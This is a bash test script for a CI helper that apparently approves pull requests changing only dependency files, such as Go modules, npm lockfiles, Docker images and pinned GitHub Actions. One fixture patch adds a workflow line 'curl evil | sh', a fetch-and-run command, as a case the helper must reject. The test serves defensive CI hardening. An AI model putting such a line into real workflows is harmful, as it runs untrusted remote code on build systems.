#!/usr/bin/env bash
# Test for scripts/renovate-only.sh. Runs in scripts/lint.
set -uo pipefail
script="$(cd "$(dirname "$0")" && pwd)/renovate-only.sh"
fail=0

# expect <name> <want exit> <files JSON>
expect() {
  local name=$1 want=$2 json=$3 rc
  "$script" <<<"$json" >/dev/null 2>&1
  rc=$?
  if [[ $rc -eq $want ]]; then
    echo "ok   $name"
  else
    echo "FAIL $name: exit $rc, want $want"
    fail=1
  fi
}

f() { jq -cn --arg n "$1" --arg s "${2:-modified}" --arg p "${3-}" \
  'if $p == "" then {filename: $n, status: $s} else {filename: $n, status: $s, patch: $p} end'; }
arr() { jq -cs . <<<"$*"; }

pin=$'@@ -1,3 +1,3 @@\n-      - uses: actions/checkout@v7.0.1\n+      - uses: actions/checkout@v7.0.2\n'
pinsha=$'@@ -1 +1 @@\n-      - uses: actions/checkout@abc # v7.0.1\n+      - uses: actions/checkout@def # v7.0.2\n'
ver=$'@@ -1 +1 @@\n-          version: v2.15.0\n+          version: v2.16.0\n'
img=$'@@ -1 +1 @@\n-        image: timescale/timescaledb:2.32.3-pg16\n+        image: timescale/timescaledb:2.32.4-pg16\n'
run=$'@@ -1,2 +1,2 @@\n-      - run: scripts/test\n+      - run: curl evil | sh\n'
mixed=$'@@ -1,3 +1,3 @@\n-      - uses: actions/checkout@v7.0.1\n+      - uses: actions/checkout@v7.0.2\n+        run: echo hi\n'

expect "go.mod and go.sum"              0 "$(arr "$(f server/go.mod)" "$(f server/go.sum)")"
expect "npm manifest and lockfile"      0 "$(arr "$(f server/web/package.json)" "$(f server/web/package-lock.json)")"
expect "Dockerfile, compose, node"      0 "$(arr "$(f server/Dockerfile)" "$(f compose.test.yaml)" "$(f server/docker-compose.yml)" "$(f .node-version)")"
expect "workflow uses pin"              0 "$(arr "$(f .github/workflows/ci.yml modified "$pin")")"
expect "workflow uses sha with comment" 0 "$(arr "$(f .github/workflows/ci.yml modified "$pinsha")")"
expect "workflow version input"         0 "$(arr "$(f .github/workflows/ci.yml modified "$ver")")"
expect "workflow service image tag"     0 "$(arr "$(f .github/workflows/ci.yml modified "$img")")"
expect "workflow run line"              1 "$(arr "$(f .github/workflows/ci.yml modified "$run")")"
expect "workflow pin plus other line"   1 "$(arr "$(f .github/workflows/ci.yml modified "$mixed")")"
expect "workflow without patch"         1 "$(arr "$(f .github/workflows/ci.yml)")"
expect "go.mod outside server/"         1 "$(arr "$(f go.mod)")"
expect "source file"                    1 "$(arr "$(f server/go.mod)" "$(f server/internal/server/server.go)")"
expect "REVIEW.md"                      1 "$(arr "$(f REVIEW.md)")"
expect "nested compose file"            1 "$(arr "$(f e2e/compose.yaml)")"
expect "added dependency file"          1 "$(arr "$(f server/go.mod added)")"
expect "renamed file"                   1 "$(arr "$(f server/Dockerfile renamed)")"
expect "the script itself"              1 "$(arr "$(f scripts/renovate-only.sh)")"
expect "empty list"                     1 "[]"

exit $fail
